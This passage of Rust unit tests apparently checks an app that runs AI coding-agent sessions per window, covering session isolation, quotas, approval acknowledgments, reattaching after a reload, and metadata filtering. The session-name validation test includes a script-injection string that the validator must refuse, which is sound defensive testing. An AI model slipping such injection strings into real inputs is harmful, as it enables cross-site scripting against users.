        assert!(da_janela(&chave("main", ""), "main"));
        assert!(da_janela(&chave("main", "p1"), "main"));
        // Another window whose label starts the same is another window.
        assert!(!da_janela(&chave("main2", ""), "main"));
        assert!(!da_janela(&chave("main2", "p1"), "main"));
    }

    #[test]
    fn nome_de_sessao_e_entrada_nao_confiavel() {
        for ok in ["", "p42", "proj-7", "a1b2c3d4-e5f6-4789-abcd-0123456789ab", "p:1.2_x"] {
            assert!(sessao_valida(ok), "{ok:?} should be accepted");
        }
        let longo = "x".repeat(65);
        for ruim in ["a b", "a\u{1f}b", "'); alert(1); ('", "p/1", "p\n1", longo.as_str()] {
            assert!(!sessao_valida(ruim), "{ruim:?} should be refused");
        }
    }

    /// 🔴 The bug 1.8.0 exists for: a new session in the window used to kill the one that was
    /// working. Two projects, two sessions, both alive.
    #[test]
    fn duas_sessoes_da_mesma_janela_convivem() {
        let sc = Sidecars::default();
        let (f1, s1) = processo("sleep 30");
        let (f2, s2) = processo("sleep 30");
        let g1 = sc.insert(chave("janela", "p1"), f1, s1);
        sc.insert(chave("janela", "p2"), f2, s2);
        assert!(vivo(&sc, &chave("janela", "p1")), "starting p2 killed p1");
        assert!(vivo(&sc, &chave("janela", "p2")));
        assert_eq!(sc.sessoes_da_janela("janela"), 2);
        // p1's generation is still the live one under ITS key: its stdout thread must be able
        // to report its end, which the old window-wide generation would have swallowed.
        assert!(sc.existe(&chave("janela", "p1")));
        sc.kill_one("janela");
        let _ = g1;
    }

    #[test]
    fn parar_uma_sessao_nao_toca_na_outra() {
        let sc = Sidecars::default();
        let (f1, s1) = processo("sleep 30");
        let pid1 = f1.id();
        let (f2, s2) = processo("sleep 30");
        sc.insert(chave("janela", "p1"), f1, s1);
        sc.insert(chave("janela", "p2"), f2, s2);

        sc.kill_sessao(&chave("janela", "p1"));

        assert!(!sc.existe(&chave("janela", "p1")));
        assert!(vivo(&sc, &chave("janela", "p2")), "stopping p1 reached p2");
        // p1 really ends: `sleep` ignores the exit request, so the deadline kills it.
        #[cfg(target_os = "linux")]
        {
            let t = std::time::Instant::now();
            while std::path::Path::new(&format!("/proc/{pid1}")).exists() && t.elapsed() < std::time::Duration::from_secs(5) {
                std::thread::sleep(std::time::Duration::from_millis(50));
            }
            assert!(!std::path::Path::new(&format!("/proc/{pid1}")).exists(), "p1 still running after its kill");
        }
        let _ = pid1;
        sc.kill_one("janela");
    }

    #[test]
    fn a_linha_vai_so_para_a_sessao_nomeada() {
        let dir = std::env::temp_dir().join(format!("shvia-sessoes-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let (a, b) = (dir.join("p1"), dir.join("p2"));
        let sc = Sidecars::default();
        let script = |f: &std::path::Path| format!("read l; echo \"$l\" > '{}'", f.display());
        let (f1, s1) = processo(&script(&a));
        let (f2, s2) = processo(&script(&b));
        let g1 = sc.insert(chave("janela", "p1"), f1, s1);
        let g2 = sc.insert(chave("janela", "p2"), f2, s2);

        assert!(sc.send_line(&chave("janela", "p2"), "para-p2"));
        assert!(sc.send_line(&chave("janela", "p1"), "para-p1"));
        // Both read one line and leave: reaping them is the wait for the writes.
        assert_eq!(sc.colher(&chave("janela", "p2"), g2), Some(Some(0)));
        assert_eq!(sc.colher(&chave("janela", "p1"), g1), Some(Some(0)));
        assert_eq!(std::fs::read_to_string(&a).unwrap().trim(), "para-p1");
        assert_eq!(std::fs::read_to_string(&b).unwrap().trim(), "para-p2");
        // A session that does not exist receives nothing, and says so.
        assert!(!sc.send_line(&chave("janela", "p3"), "ninguem"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Reload and window close still end everything the window started — and nothing else.
    #[test]
    fn fechar_a_janela_encerra_todas_as_dela_e_so_as_dela() {
        let sc = Sidecars::default();
        for (janela, sessao) in [("janela", ""), ("janela", "p1"), ("janela", "p2"), ("outra", "p1")] {
            let (f, s) = processo("sleep 30");
            sc.insert(chave(janela, sessao), f, s);
        }
        assert!(sc.tem_sessao("janela"));
        sc.kill_one("janela");
        assert_eq!(sc.sessoes_da_janela("janela"), 0);
        assert!(!sc.tem_sessao("janela"));
        assert!(vivo(&sc, &chave("outra", "p1")), "closing one window reached another");
        sc.kill_one("outra");
    }

    #[test]
    fn so_uma_sessao_nova_conta_para_o_teto() {
        let sc = Sidecars::default();
        for i in 0..MAX_SESSOES_POR_JANELA {
            assert!(sc.cabe("janela", &chave("janela", &format!("p{i}"))), "session {i} refused below the cap");
            let (f, s) = processo("sleep 30");
            sc.insert(chave("janela", &format!("p{i}")), f, s);
        }
        assert!(!sc.cabe("janela", &chave("janela", "mais-uma")), "the cap let one more in");
        // A respawn of an existing session replaces it, so it always fits.
        assert!(sc.cabe("janela", &chave("janela", "p0")));
        // The cap is per window.
        assert!(sc.cabe("outra", &chave("outra", "p0")));
        sc.kill_one("janela");
    }
}

#[cfg(test)]
mod tests_quota_folder {
    use super::*;

    #[test]
    fn a_changed_level_waits_for_confirmation_from_the_same_process() {
        let sc = Sidecars::default();
        let key = chave("main", "waiting");
        let meta = info_da_sessao(None, "/demo", "claude", "auto");
        sc.regs.lock().unwrap().insert(key.clone(), Registro::novo(4, true, meta));
        assert_eq!(sc.quota_approval(&key, 4).as_deref(), Some("auto"));
        sc.expect_quota_approval(&key, &"manual".into());
        assert!(sc.quota_approval(&key, 4).is_none());
        // Simulate the session metadata change on the live bridge's private reply.
        sc.regs.lock().unwrap().get_mut(&key).unwrap().info["aprovacao"] = "manual".into();
        assert_eq!(sc.quota_approval(&key, 4).as_deref(), Some("manual"));
        assert!(sc.quota_approval(&key, 5).is_none());
        sc.expect_quota_approval(&key, &"full".into());
        assert!(sc.quota_approval(&key, 4).is_none());
    }

    #[test]
    fn quota_refuses_other_work_in_the_same_folder_until_the_turn_finishes() {
        let sc = Sidecars::default();
        let info = serde_json::json!({"pasta":std::env::temp_dir(),"motor":"claude","projectId":"42"});
        let key = chave("main", "waiting");
        let other = chave("main", "other");
        sc.regs.lock().unwrap().insert(key.clone(), Registro::novo(4, true, info.clone()));
        sc.regs.lock().unwrap().insert(other.clone(), Registro::novo(6, true, info));
        assert!(sc.idle_for_quota(&key, 4));
        assert!(!sc.idle_for_quota(&key, 3));
        sc.anotar_entrada(&other, r#"{"type":"user","text":"work"}"#);
        assert!(!sc.idle_for_quota(&key, 4));
        sc.anotar_saida(&other, 6, r#"{"type":"turn_done"}"#).unwrap();
        assert!(sc.idle_for_quota(&key, 4));
    }

    #[test]
    fn failed_writes_release_only_the_reservation_they_made() {
        let sc = Sidecars::default();
        let info = serde_json::json!({"pasta":std::env::temp_dir()});
        let key = chave("main", "waiting");
        sc.regs.lock().unwrap().insert(key.clone(), Registro::novo(1, true, info));
        // The process is gone. No write can reach its stdin.
        assert!(!sc.send_quota_commit(&key, 1, "{}"));
        assert!(sc.idle_for_quota(&key, 1));
        assert!(!sc.send_turn(&key, "{}", None));
        assert!(sc.idle_for_quota(&key, 1));
        sc.anotar_entrada(&key, r#"{"type":"user"}"#);
        assert!(!sc.send_turn(&key, "{}", None));
        sc.anotar_saida(&key, 1, r#"{"type":"quota_refused"}"#).unwrap();
        assert!(!sc.idle_for_quota(&key, 1));
    }

    #[test]
    fn quota_checks_the_canonical_folder_across_windows_and_engines() {
        let sc = Sidecars::default();
        let dir = std::env::temp_dir().join(format!("code-busy-{}", uuid::Uuid::new_v4()));
        let nested = dir.join("nested");
        std::fs::create_dir_all(&nested).unwrap();
        let key = chave(&chave("main", "owner"), "waiting");
        let other = chave(&chave("other-window", "other-owner"), "waiting");
        let project = serde_json::json!({"pasta":dir,"motor":"claude","projectId":"42"});
        sc.regs.lock().unwrap().insert(key.clone(), Registro::novo(1, true, project));
        for (folder, available) in [(nested.clone(), true), (nested.join(".."), false)] {
            let info = serde_json::json!({"pasta":folder,"motor":"codex","projectId":"531"});
            sc.regs.lock().unwrap().insert(other.clone(), Registro::novo(2, true, info));
            sc.anotar_saida(&other, 2, r#"{"type":"gate_request","id":"g"}"#).unwrap();
            sc.soltar_janela("other-window");
            assert_eq!(sc.idle_for_quota(&key, 1), available);
            sc.anotar_fim(&other, 2, r#"{"type":"exited"}"#).unwrap();
            assert!(sc.idle_for_quota(&key, 1));
        }
        std::fs::remove_dir_all(dir).unwrap();
    }
}

#[cfg(test)]
// 1.8.2: an agent survives a new document in its window (ADR-037). The engine side
// runs real processes, like `tests_sessoes`: who is let go of and who is ended lives in the
// choreography. The log and the state a bare page needs are read straight from `Registro`.
// Unix only: the engines here are `/bin/sh` scripts (see `tests_colher`).
#[cfg(unix)]
mod tests_retomada {
    use super::*;
    use std::process::Stdio;

    fn processo() -> (Child, ChildStdin) {
        let mut filho = crate::processo::comando("/bin/sh")
            .args(["-c", "sleep 30"])
            .stdin(Stdio::piped())
            .stdout(Stdio::null())
            .spawn()
            .expect("spawn do /bin/sh");
        let stdin = filho.stdin.take().expect("stdin");
        (filho, stdin)
    }

    fn vivo(sc: &Sidecars, chave: &str) -> bool {
        let mut m = sc.map.lock().unwrap();
        match m.get_mut(chave).and_then(|o| o.as_mut()) {
            Some(s) => matches!(s.child.try_wait(), Ok(None)),
            None => false,
        }
    }

    /// The engine exits on its own: what `colher` sees, without waiting 30 s for `sleep`.
    fn morre(sc: &Sidecars, k: &str) {
        let s = sc.map.lock().unwrap().remove(k).flatten();
        if let Some(mut s) = s {
            let _ = s.child.kill();
            let _ = s.child.wait();
        }
    }

    fn info(rotulo: &str) -> serde_json::Value {
        serde_json::json!({ "projectId": "42", "rotulo": rotulo, "pasta": "/tmp", "motor": "claude", "aprovacao": "auto" })
    }

    #[test]
    fn claude_only_confirms_the_current_ticket_and_keeps_the_open_gate_on_reload() {
        let sc = Sidecars::default();
        let key = chave("main", "p1");
        let (child, stdin) = processo();
        let gen = sc.insert_com(key.clone(), child, stdin, true, info("example"));
        sc.anotar_saida(&key, gen, r#"{"type":"gate_request","id":"g1"}"#).unwrap();
        let request = |level: &str| {
            let rx = sc.request_approval(&key, &level.into()).unwrap().unwrap();
            let ticket = sc.regs.lock().unwrap()[&key].pending_approval.as_ref().unwrap().ticket.clone();
            (rx, ticket)
        };
        let ack = |gen, ticket: &str, level: &str| {
            let line = serde_json::json!({"type":"__approval_applied", "level":level, "ticket":ticket});
            assert!(sc.anotar_saida(&key, gen, &line.to_string()).is_none());
        };
        let (old, first) = request("edit");
        assert_eq!(old.try_recv(), Err(mpsc::TryRecvError::Empty), "a pipe write alone cannot confirm a change");
        sc.expect_quota_approval(&key, &"manual".into());
        assert!(sc.quota_approval(&key, gen).is_none());
        let (current, second) = request("manual");
        assert_eq!(old.try_recv(), Err(mpsc::TryRecvError::Disconnected));
        ack(gen, &first, "edit");
        ack(gen + 1, &second, "manual");
        ack(gen, &second, "unknown");
        assert_eq!(current.try_recv(), Err(mpsc::TryRecvError::Empty));
        assert_eq!(sc.listar("main")[0]["info"]["aprovacao"], "auto");
        ack(gen, &second, "manual");
        assert_eq!(current.try_recv().unwrap(), "manual");
        assert_eq!(sc.quota_approval(&key, gen).as_deref(), Some("manual"));
        ack(gen, &second, "auto");
        sc.soltar_janela("main");
        let session = &sc.listar("main")[0];
        assert_eq!(session["info"]["aprovacao"], "manual");
        assert_eq!(session["abertos"][0]["id"], "g1");
        assert_eq!(session["seq"], 1);
        assert!(!session.to_string().contains(&second));
        assert!(sc.request_approval(&key, &"auto".into()).is_err());
        sc.kill_one("main");
    }

    #[test]
    fn approval_acknowledgments_are_local_to_claude_and_preserve_plan() {
        let sc = Sidecars::default();
        let key = chave("main", "p1");
        for engine in ["gateway", "codex", "claude"] {
            let mut meta = info("example");
            meta["motor"] = engine.into();
            let (child, stdin) = processo();
            let gen = sc.insert_com(key.clone(), child, stdin, true, meta);
            let rx = sc.request_approval(&key, &"plan".into()).unwrap();
            if engine == "claude" {
                let ticket = sc.regs.lock().unwrap()[&key].pending_approval.as_ref().unwrap().ticket.clone();
                let line = serde_json::json!({"type":"__approval_applied","ticket":ticket,"level":"manual"});
                sc.anotar_saida(&key, gen, &line.to_string());
                assert_eq!(rx.unwrap().try_recv().unwrap(), "manual");
                assert_eq!(sc.listar("main")[0]["info"]["aprovacao"], "plan");
            } else {
                assert!(rx.is_none());
            }
            sc.kill_one("main");
        }
    }

    fn ha_quanto(segundos: u64) -> Instant {
        Instant::now().checked_sub(Duration::from_secs(segundos)).expect("clock too young for the test")
    }

    #[test]
    fn quota_commit_reserves_the_folder_across_processes_before_acknowledgment() {
        let sc = Sidecars::default();
        let one = chave("first", "session");
        let two = chave("second", "session");
        let (child, input) = processo();
        let first = sc.insert_com(one.clone(), child, input, true, info("first"));
        let (child, input) = processo();
        let second = sc.insert_com(two.clone(), child, input, true, info("second"));
        let commit = r#"{"type":"__quota_commit"}"#;
        assert!(sc.idle_for_quota(&one, first));
        assert!(sc.idle_for_quota(&two, second));
        assert!(!sc.send_quota_commit(&one, second, commit));
        assert!(sc.send_quota_commit(&one, first, commit));
        assert!(!sc.send_quota_commit(&two, second, commit));
        sc.anotar_saida(&one, first, r#"{"type":"quota_refused"}"#).unwrap();
        assert!(sc.send_quota_commit(&two, second, commit));
        sc.anotar_saida(&two, second, r#"{"type":"quota_started"}"#).unwrap();
        assert!(!sc.send_quota_commit(&one, first, commit));
        sc.anotar_saida(&two, second, r#"{"type":"turn_done"}"#).unwrap();
        assert!(sc.idle_for_quota(&one, first));
        // Hold the pipe registry to observe the interval before a user's first
        // byte is written. The other runner must already see that turn as busy.
        std::thread::scope(|scope| {
            let pipes = sc.map.lock().unwrap();
            let writer = scope.spawn(|| sc.send_turn(&two, r#"{"type":"user"}"#, None));
            let deadline = Instant::now() + Duration::from_secs(3);
            while sc.idle_for_quota(&one, first) && Instant::now() < deadline {
                std::thread::sleep(Duration::from_millis(5));
            }
            let blocked = !sc.idle_for_quota(&one, first);
            drop(pipes);
            assert!(writer.join().unwrap());
            assert!(blocked);
        });
        assert!(!sc.idle_for_quota(&one, first));
        morre(&sc, &two);
        sc.anotar_fim(&two, second, r#"{"type":"exited"}"#).unwrap();
        assert!(sc.idle_for_quota(&one, first));
        morre(&sc, &one);
    }

    /// 🔴 The owner's case (26/09/2026): a reload used to end the agent at work. A resumable
    /// session is let go of and keeps running; one whose page never declared it would come back
    /// ends, as every session did before; another window is not touched.
    #[test]
    fn um_documento_novo_solta_a_retomavel_e_encerra_a_outra() {
        let sc = Sidecars::default();
        let (f1, s1) = processo();
        let (f2, s2) = processo();
        let (f3, s3) = processo();
        sc.insert_com(chave("janela", "p1"), f1, s1, true, info("RADIANT"));
        sc.insert_com(chave("janela", "p2"), f2, s2, false, info("AUDITOR"));
        sc.insert_com(chave("outra", "p1"), f3, s3, true, info("TDAH"));

        assert_eq!(sc.soltar_janela("janela"), 1);

        assert!(vivo(&sc, &chave("janela", "p1")), "the reload ended the resumable agent");
        assert!(!sc.existe(&chave("janela", "p2")), "a session with no promise to re-attach survived the reload");
        assert!(vivo(&sc, &chave("outra", "p1")), "the reload of one window reached another");
        let lista = sc.listar("janela");
        assert_eq!(lista.len(), 1);
        assert_eq!(lista[0]["sessao"], "p1");
        assert_eq!(lista[0]["anexada"], false);
        assert_eq!(lista[0]["info"]["rotulo"], "RADIANT");
        sc.kill_one("janela");
        sc.kill_one("outra");
    }

    #[test]
    fn activity_is_owner_scoped_read_only_and_separates_process_generations() {
        let sc = Sidecars::default();
        let owner = chave("win", "account");
        let key = chave(&owner, "private-session");
        let mut r = Registro::novo(1, true, info("private-name"));
        r.anotar_saida(r#"{"type":"gate_request","id":"g","preview":"private-operation"}"#);
        r.anexada = false;
        let mut ended = Registro::novo(4, true, info("ended"));
        ended.anotar_saida(r#"{"type":"exited"}"#);
        {
            let mut records = sc.regs.lock().unwrap();
            records.insert(key.clone(), r);
            records.insert(chave("win", "account2"), Registro::novo(2, true, info("other owner")));
            records.insert(chave("other", "account"), Registro::novo(3, true, info("other window")));
            records.insert(chave(&owner, "ended"), ended);
        }
        let before = sc.listar(&owner);
        let value = sc.session_summaries(&owner).unwrap();
        let id = value["sessions"][0]["id"].as_str().unwrap();
        assert!(uuid::Uuid::parse_str(id).is_ok());
        assert_eq!(value["sessions"], serde_json::json!([{ "id": id, "status": "waiting" }]));
        assert_eq!(value["source"], "desktop");
        assert_eq!(value.as_object().unwrap().len(), 3);
        assert_eq!(sc.session_summaries(&owner).unwrap()["sessions"], value["sessions"]);
        assert_eq!(sc.listar(&owner), before);
        sc.regs.lock().unwrap().get_mut(&key).unwrap().anotar_entrada(r#"{"id":"g","decision":"reject"}"#);
        assert_eq!(sc.session_summaries(&owner).unwrap()["sessions"][0]["status"], "running");
        sc.regs.lock().unwrap().insert(key, Registro::novo(5, true, info("same name")));
        let after = sc.session_summaries(&owner).unwrap();
        assert_ne!(after["sessions"][0]["id"], id);
        assert_eq!(after["sessions"][0]["status"], "idle");
    }

    /// Detached, a line is logged and not delivered; the page that comes back gets exactly the
    /// lines after the last one it handled, in order, and the next ones live again.
    #[test]
    fn an_old_owner_cannot_address_a_replacement_with_the_same_name() {
        let sidecars = Sidecars::default();
        let old_owner = chave("janela", "old-scope");
        let new_owner = chave("janela", "new-scope");
        let old_key = chave(&old_owner, "project");
        let new_key = chave(&new_owner, "project");
        let mut record = Registro::novo(1, true, info("new account"));
        record.anotar_saida(r#"{"type":"text","delta":"private"}"#);
        sidecars.regs.lock().unwrap().insert(new_key.clone(), record);

        assert!(sidecars.listar(&old_owner).is_empty());
        assert!(!sidecars.send_line(&old_key, "{}"));
        assert!(sidecars.anexar(&old_owner, "project", 0).is_none());
        sidecars.kill_sessao(&old_key);
        assert!(sidecars.anexar(&new_owner, "project", 0).is_some());
        sidecars.kill_one("janela");
        assert!(!sidecars.regs.lock().unwrap().contains_key(&new_key));
    }

    #[test]
    fn a_pagina_que_volta_recebe_o_que_perdeu_e_so_isso() {
        let sc = Sidecars::default();
        let (f, s) = processo();
        let k = chave("janela", "p1");
        let gen = sc.insert_com(k.clone(), f, s, true, info("RADIANT"));

        let (n1, anexada, _) = sc.anotar_saida(&k, gen, r#"{"type":"text","delta":"a"}"#).unwrap();
        assert!(anexada, "a fresh session is attached to the page that spawned it");
        sc.soltar_janela("janela");
        let (n2, anexada, _) = sc.anotar_saida(&k, gen, r#"{"type":"text","delta":"b"}"#).unwrap();
        assert!(!anexada, "a line was delivered into the next page while no page had asked for it");
        let (n3, _, _) = sc.anotar_saida(&k, gen, r#"{"type":"turn_done"}"#).unwrap();
        assert_eq!((n1, n2, n3), (1, 2, 3));

        let Retomada { eventos, ate, lacuna, encerrada } = sc.anexar("janela", "p1", n1).expect("the session is there");
        assert_eq!(eventos.iter().map(|(n, _)| *n).collect::<Vec<_>>(), vec![2, 3], "the page must get what it missed, in order, and nothing it had");
        assert!(eventos[0].1.contains("\"b\""));
        assert_eq!((ate, lacuna, encerrada), (3, false, false));
        let (_, anexada, _) = sc.anotar_saida(&k, gen, r#"{"type":"text","delta":"c"}"#).unwrap();
        assert!(anexada, "after attach the lines go live again");
        // Another window cannot take it, and a name nobody has answers None.
        assert!(sc.anexar("outra", "p1", 0).is_none());
        assert!(sc.anexar("janela", "p9", 0).is_none());
        sc.kill_one("janela");
    }

    /// A line of a generation that is no longer the live one is not logged under the new one.
    #[test]
    fn linha_de_geracao_velha_nao_entra_no_log_da_nova() {
        let sc = Sidecars::default();
        let k = chave("janela", "p1");
        let (f1, s1) = processo();
        let velha = sc.insert_com(k.clone(), f1, s1, true, info("x"));
        let (f2, s2) = processo();
        let nova = sc.insert_com(k.clone(), f2, s2, true, info("x"));
        assert!(sc.anotar_saida(&k, velha, r#"{"type":"text","delta":"velha"}"#).is_none());
        assert_eq!(sc.anotar_saida(&k, nova, r#"{"type":"text","delta":"nova"}"#).map(|t| t.0), Some(1));
        sc.kill_one("janela");
    }

    /// What a page with nothing of its own (no `sessionStorage`) needs: is a turn in flight,
    /// and which gate or Run stop is still waiting for an answer.
    #[test]
    fn ocupado_e_pedidos_abertos_seguem_as_linhas_dos_dois_lados() {
        let mut r = Registro::novo(1, true, info("x"));
        r.anotar_entrada(r#"{"type":"user","text":"faça"}"#);
        assert!(r.ocupado);
        r.anotar_saida(r#"{"type":"gate_request","id":"g1","scope":"Bash","policy":"confirm","preview":{"kind":"command","command":"ls"}}"#);
        r.anotar_saida(r#"{"type":"stop_request","id":"s-1","iteration":1,"last":"pronto"}"#);
        assert_eq!(r.abertos.len(), 2);
        let listado = r.como_json("p1");
        assert_eq!(listado["abertos"][0]["id"], "g1", "the open gate must come back as the engine sent it");
        assert_eq!(listado["abertos"][1]["type"], "stop_request");
        r.anotar_entrada(r#"{"id":"g1","decision":"approve"}"#);
        assert_eq!(r.abertos.len(), 1, "an answered gate stayed open");
        assert_eq!(r.abertos[0].0, "s-1");
        r.anotar_saida(r#"{"type":"turn_done"}"#);
        assert!(!r.ocupado);
        assert!(r.abertos.is_empty(), "a closed turn left a request open");
        // `model` is announced at start and `usage` right before the end: neither is a turn.
        r.anotar_saida(r#"{"type":"model","model":"claude-x"}"#);
        r.anotar_saida(r#"{"type":"usage","tokens":1}"#);
        assert!(!r.ocupado);
        // A line that is not JSON is still logged (the page drops it, as it always did).
        let antes = r.log.len();
        r.anotar_saida("não é json");
        assert_eq!(r.log.len(), antes + 1);
    }

    /// Past the cap the oldest lines go, and the page that asks from before them is told.
    #[test]
    fn log_cheio_perde_o_mais_velho_e_diz_que_perdeu() {
        let mut r = Registro::novo(1, true, info("x"));
        let grande = format!(r#"{{"type":"text","delta":"{}"}}"#, "x".repeat(LOG_MAX_BYTES / 4));
        for _ in 0..6 {
            r.anotar_saida(&grande);
        }
        assert!(r.bytes <= LOG_MAX_BYTES, "the log grew past its cap: {} bytes", r.bytes);
        let primeiro = r.log.front().unwrap().0;
        assert!(primeiro > 1, "nothing was dropped: the test did not fill the log");
        let (eventos, lacuna) = r.depois_de(0);
        assert!(lacuna, "lines the page never had were dropped and nobody said so");
        assert_eq!(eventos.len(), r.log.len());
        let (_, lacuna) = r.depois_de(primeiro - 1);
        assert!(!lacuna, "asking from right before the oldest line is not a gap");
        let (eventos, lacuna) = r.depois_de(r.seq);
        assert!(eventos.is_empty() && !lacuna, "a page that has everything has no gap");
    }

    /// An engine that ends with no page attached leaves its `exited` for the next page, which
    /// learns it once; with a page attached the page gets it live and nothing is kept.
    #[test]
    fn fim_sem_pagina_espera_a_proxima_e_com_pagina_nao_fica() {
        let sc = Sidecars::default();
        let (f1, s1) = processo();
        let k1 = chave("janela", "p1");
        let g1 = sc.insert_com(k1.clone(), f1, s1, true, info("x"));
        sc.soltar_janela("janela");
        morre(&sc, &k1);
        let (n, anexada) = sc.anotar_fim(&k1, g1, r#"{"type":"exited","reason":"erro","code":1}"#).unwrap();
        assert!(!anexada);
        let lista = sc.listar("janela");
        assert_eq!(lista.len(), 1, "an agent that ended alone vanished before any page learned it");
        assert_eq!(lista[0]["encerrada"], true);
        let Retomada { eventos, encerrada, .. } = sc.anexar("janela", "p1", 0).unwrap();
        assert!(encerrada);
        assert_eq!(eventos.last().map(|(s, _)| *s), Some(n));
        assert!(sc.listar("janela").is_empty(), "the page learned the end; the record must go");

        let (f2, s2) = processo();
        let k2 = chave("janela", "p2");
        let g2 = sc.insert_com(k2.clone(), f2, s2, true, info("x"));
        morre(&sc, &k2);
        let (_, anexada) = sc.anotar_fim(&k2, g2, r#"{"type":"exited","reason":"fim","code":0}"#).unwrap();
        assert!(anexada);
        assert!(sc.listar("janela").is_empty(), "an end the page received live was kept anyway");
    }

    /// The pass over detached sessions: an idle one nobody came back for is ended; a working one
    /// is never ended for being alone; one waiting for a person is told once, after a reload's
    /// worth of time; an ended one nobody learned about is forgotten after its time.
    #[test]
    fn a_varredura_encerra_a_ociosa_avisa_a_que_espera_e_poupa_a_que_trabalha() {
        let sc = Sidecars::default();
        let mut gens = Vec::new();
        for nome in ["ociosa", "trabalhando", "esperando", "recarregou"] {
            let (f, s) = processo();
            gens.push(sc.insert_com(chave("janela", nome), f, s, true, info(nome)));
        }
        sc.anotar_entrada(&chave("janela", "trabalhando"), r#"{"type":"user","text":"x"}"#);
        sc.anotar_saida(&chave("janela", "esperando"), gens[2], r#"{"type":"gate_request","id":"g1"}"#);
        sc.anotar_saida(&chave("janela", "recarregou"), gens[3], r#"{"type":"gate_request","id":"g2"}"#);
        sc.soltar_janela("janela");
        {
            let mut regs = sc.regs.lock().unwrap();
            let longe = ha_quanto(OCIOSA_SEM_PAGINA.as_secs() + 1);
            for nome in ["ociosa", "trabalhando", "esperando"] {
                regs.get_mut(&chave("janela", nome)).unwrap().solta_desde = Some(longe);
            }
            regs.get_mut(&chave("janela", "esperando")).unwrap().abertos[0].2 = longe;
            // "recarregou": the gate is old, but the page left a second ago — a reload.
            regs.get_mut(&chave("janela", "recarregou")).unwrap().abertos[0].2 = longe;
        }

        let avisos = sc.varrer();
        assert_eq!(avisos, vec![Aviso::Esperando("esperando".into())], "wrong notices: {avisos:?}");
        assert!(!sc.existe(&chave("janela", "ociosa")), "an idle agent nobody came back for was kept");
        assert!(vivo(&sc, &chave("janela", "trabalhando")), "a working agent was ended for being alone");
        assert!(vivo(&sc, &chave("janela", "esperando")), "an agent waiting for a person was ended");
        assert!(sc.varrer().is_empty(), "the same wait was notified twice");

        // An ended one past its time is forgotten.
        {
            let mut regs = sc.regs.lock().unwrap();
            let r = regs.get_mut(&chave("janela", "trabalhando")).unwrap();
            r.encerrada = true;
            r.solta_desde = Some(ha_quanto(ENCERRADA_SEM_PAGINA.as_secs() + 1));
        }
        sc.varrer();
        assert!(sc.listar("janela").iter().all(|s| s["sessao"] != "trabalhando"));
        sc.kill_one("janela");
    }

    /// The notice for a turn that ended while no page was watching, and none within a reload.
    #[test]
    fn fim_de_turno_sem_pagina_avisa_so_depois_de_um_reload() {
        let mut r = Registro::novo(1, true, info("RADIANT"));
        r.anexada = false;
        r.solta_desde = Some(Instant::now());
        assert_eq!(r.anotar_saida(r#"{"type":"turn_done"}"#).1, None, "a reload's worth of absence produced a notice");
        r.solta_desde = Some(ha_quanto(AVISO_APOS.as_secs() + 1));
        assert_eq!(r.anotar_saida(r#"{"type":"turn_done"}"#).1, Some(Aviso::Terminou("RADIANT".into())));
        r.anexada = true;
        assert_eq!(r.anotar_saida(r#"{"type":"turn_done"}"#).1, None, "an attached page was notified natively");
    }

    /// `meta` is the page's: only a checked project id and a clean name pass.
    #[test]
    fn o_que_a_pagina_declara_passa_filtrado() {
        let i = info_da_sessao(Some(&serde_json::json!({ "projectId": 42, "rotulo": "  RADIANT\u{7}  ", "x": "y" })), "/p", "claude", "auto");
        assert_eq!(i["projectId"], "42");
        assert_eq!(i["rotulo"], "RADIANT");
        assert!(i.get("x").is_none(), "an unknown field passed");
        assert_eq!((i["pasta"].as_str(), i["motor"].as_str(), i["aprovacao"].as_str()), (Some("/p"), Some("claude"), Some("auto")));
        let longo = "r".repeat(200);
        let i = info_da_sessao(Some(&serde_json::json!({ "projectId": "a/b", "rotulo": longo })), "/p", "gateway", "tudo");
        assert!(i.get("projectId").is_none(), "a project id with a slash passed");
        assert_eq!(i["rotulo"].as_str().map(|s| s.chars().count()), Some(80));
        assert_eq!(i["aprovacao"], "manual", "an unknown approval mode must fall to the strictest");
        let i = info_da_sessao(None, "/p", "claude", "plan");
        assert_eq!(i["aprovacao"], "plan", "a Plan session would come back as Manual, and its cards would offer to run");
        assert!(info_da_sessao(None, "/p", "codex", "edit").get("rotulo").is_none());
    }
}
